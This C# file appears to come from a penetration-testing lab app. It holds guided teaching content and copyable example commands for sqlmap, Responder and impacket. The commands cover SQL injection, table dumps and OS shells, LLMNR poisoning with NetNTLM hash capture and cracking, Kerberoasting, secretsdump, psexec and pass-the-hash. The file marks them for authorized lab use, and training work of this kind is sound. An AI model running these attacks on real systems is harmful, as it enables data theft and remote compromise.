using System.Collections.Generic;

namespace RangeForge.App.Services;

/// <summary>A copyable example command shown in a guided-tool doc; clicking it loads it into the terminal.</summary>
public sealed record GuidedCommand(string Label, string Command);

/// <summary>A titled block of guidance with optional example commands.</summary>
public sealed record GuidedSection(string Heading, string Body, IReadOnlyList<GuidedCommand> Commands);

/// <summary>
/// One guided Kali tool: teaching content shown on the left of the Kali Toolkit tab. RangeForge does
/// not run these itself — it explains them and loads example commands into a live SSH terminal the
/// operator drives. Authorized/lab use only; every command is scope-checked by the operator.
/// </summary>
public sealed record GuidedTool(string Id, string Name, string Blurb, string InstallCheck,
                                string InstallHint, IReadOnlyList<GuidedSection> Sections);

/// <summary>Content library for the guided Kali tools (sqlmap, Responder, impacket, …).</summary>
public static class GuidedToolDocs
{
    private static GuidedCommand C(string label, string cmd) => new(label, cmd);

    public static readonly List<GuidedTool> All = new()
    {
        new GuidedTool(
            "sqlmap", "sqlmap — SQL injection",
            "Automates finding and exploiting SQL injection. Point it at a URL, a POST body, or a saved " +
            "Burp request; it fingerprints the DBMS, then can enumerate and dump data or get a shell.",
            "command -v sqlmap",
            "Kali: preinstalled. Otherwise: sudo apt install -y sqlmap",
            new List<GuidedSection>
            {
                new("1. Test a parameter",
                    "Give sqlmap an injectable parameter. --batch takes the default answer at every prompt.",
                    new List<GuidedCommand> {
                        C("GET parameter", "sqlmap -u \"http://TARGET/page.php?id=1\" --batch"),
                        C("POST data", "sqlmap -u \"http://TARGET/login\" --data=\"user=a&pass=b\" --batch"),
                        C("From a saved Burp/ZAP request", "sqlmap -r /tmp/request.txt --batch"),
                    }),
                new("2. Enumerate",
                    "Once injectable, walk the database: current user/db, then databases, tables, columns.",
                    new List<GuidedCommand> {
                        C("Banner / current user / db", "sqlmap -u \"http://TARGET/page.php?id=1\" --batch --banner --current-user --current-db"),
                        C("List databases", "sqlmap -u \"http://TARGET/page.php?id=1\" --batch --dbs"),
                        C("List tables in a db", "sqlmap -u \"http://TARGET/page.php?id=1\" --batch -D DBNAME --tables"),
                        C("Dump a table", "sqlmap -u \"http://TARGET/page.php?id=1\" --batch -D DBNAME -T users --dump"),
                    }),
                new("3. Go deeper",
                    "Raise coverage/aggression, bypass simple WAFs, or drop to an OS/SQL shell. Use higher " +
                    "--level/--risk only in scope — they send many more payloads.",
                    new List<GuidedCommand> {
                        C("More tests", "sqlmap -u \"http://TARGET/page.php?id=1\" --batch --level=5 --risk=3"),
                        C("WAF-bypass tamper", "sqlmap -u \"http://TARGET/page.php?id=1\" --batch --tamper=space2comment,between"),
                        C("Interactive SQL shell", "sqlmap -u \"http://TARGET/page.php?id=1\" --batch --sql-shell"),
                        C("OS shell (if supported)", "sqlmap -u \"http://TARGET/page.php?id=1\" --batch --os-shell"),
                    }),
            }),

        new GuidedTool(
            "responder", "Responder — LLMNR/NBT-NS poisoning",
            "Answers LLMNR/NBT-NS/MDNS name-resolution requests on the local segment to capture NetNTLM " +
            "hashes from Windows hosts. Lab/internal engagements only — it affects every machine on the wire.",
            "command -v responder",
            "Kali: preinstalled. Otherwise: sudo apt install -y responder",
            new List<GuidedSection>
            {
                new("1. Pick your interface",
                    "Find the interface on the target network (e.g. eth0, tun0).",
                    new List<GuidedCommand> { C("List interfaces", "ip -brief addr") }),
                new("2. Analyze first (no poisoning)",
                    "Passive mode watches requests without answering — confirm you're on the right segment " +
                    "before you poison anything.",
                    new List<GuidedCommand> { C("Analyze mode", "sudo responder -I eth0 -A") }),
                new("3. Poison & capture",
                    "-w enables the WPAD rogue proxy, -v is verbose. Leave it running; hashes print live and " +
                    "are written to the logs dir. Stop with the Ctrl-C button.",
                    new List<GuidedCommand> {
                        C("Run responder", "sudo responder -I eth0 -wv"),
                        C("Show captured NetNTLMv2", "cat /usr/share/responder/logs/*NTLMv2* 2>/dev/null"),
                    }),
                new("4. Crack the hashes",
                    "Feed captured NetNTLMv2 to hashcat (mode 5600) — or paste them into RangeForge's Hashcat " +
                    "tool, which can use your GPU selection.",
                    new List<GuidedCommand> {
                        C("hashcat NetNTLMv2", "hashcat -m 5600 /usr/share/responder/logs/hashes.txt /usr/share/wordlists/rockyou.txt"),
                    }),
            }),

        new GuidedTool(
            "impacket", "impacket — AD / Windows toolkit",
            "A suite of Python tools for Windows/Active Directory: credential dumping, Kerberoasting, " +
            "AS-REP roasting, and remote execution. On Kali the binaries are named impacket-<tool>.",
            "command -v impacket-secretsdump || command -v secretsdump.py",
            "Kali: preinstalled (impacket-*). Otherwise: pipx install impacket",
            new List<GuidedSection>
            {
                new("Kerberoasting (GetUserSPNs)",
                    "Request service tickets for SPN accounts and crack them offline (hashcat -m 13100). " +
                    "Needs any valid domain creds.",
                    new List<GuidedCommand> {
                        C("Request TGS", "impacket-GetUserSPNs DOMAIN/user:password -dc-ip DC_IP -request"),
                    }),
                new("AS-REP roasting (GetNPUsers)",
                    "Find accounts with pre-auth disabled and grab their AS-REP (crack with hashcat -m 18200). " +
                    "Works with a userlist and no password.",
                    new List<GuidedCommand> {
                        C("AS-REP roast", "impacket-GetNPUsers DOMAIN/ -usersfile users.txt -dc-ip DC_IP -no-pass"),
                    }),
                new("Dump secrets (secretsdump)",
                    "Dump local SAM / domain (DCSync) secrets with admin creds — the practical Mimikatz on Linux.",
                    new List<GuidedCommand> {
                        C("secretsdump over the wire", "impacket-secretsdump DOMAIN/user:password@TARGET_IP"),
                    }),
                new("Remote execution",
                    "Get a shell on a Windows host with admin creds (or a captured hash — pass-the-hash).",
                    new List<GuidedCommand> {
                        C("psexec", "impacket-psexec DOMAIN/user:password@TARGET_IP"),
                        C("wmiexec (quieter)", "impacket-wmiexec DOMAIN/user:password@TARGET_IP"),
                        C("pass-the-hash", "impacket-psexec DOMAIN/user@TARGET_IP -hashes LM:NT"),
                    }),
            }),
    };
}
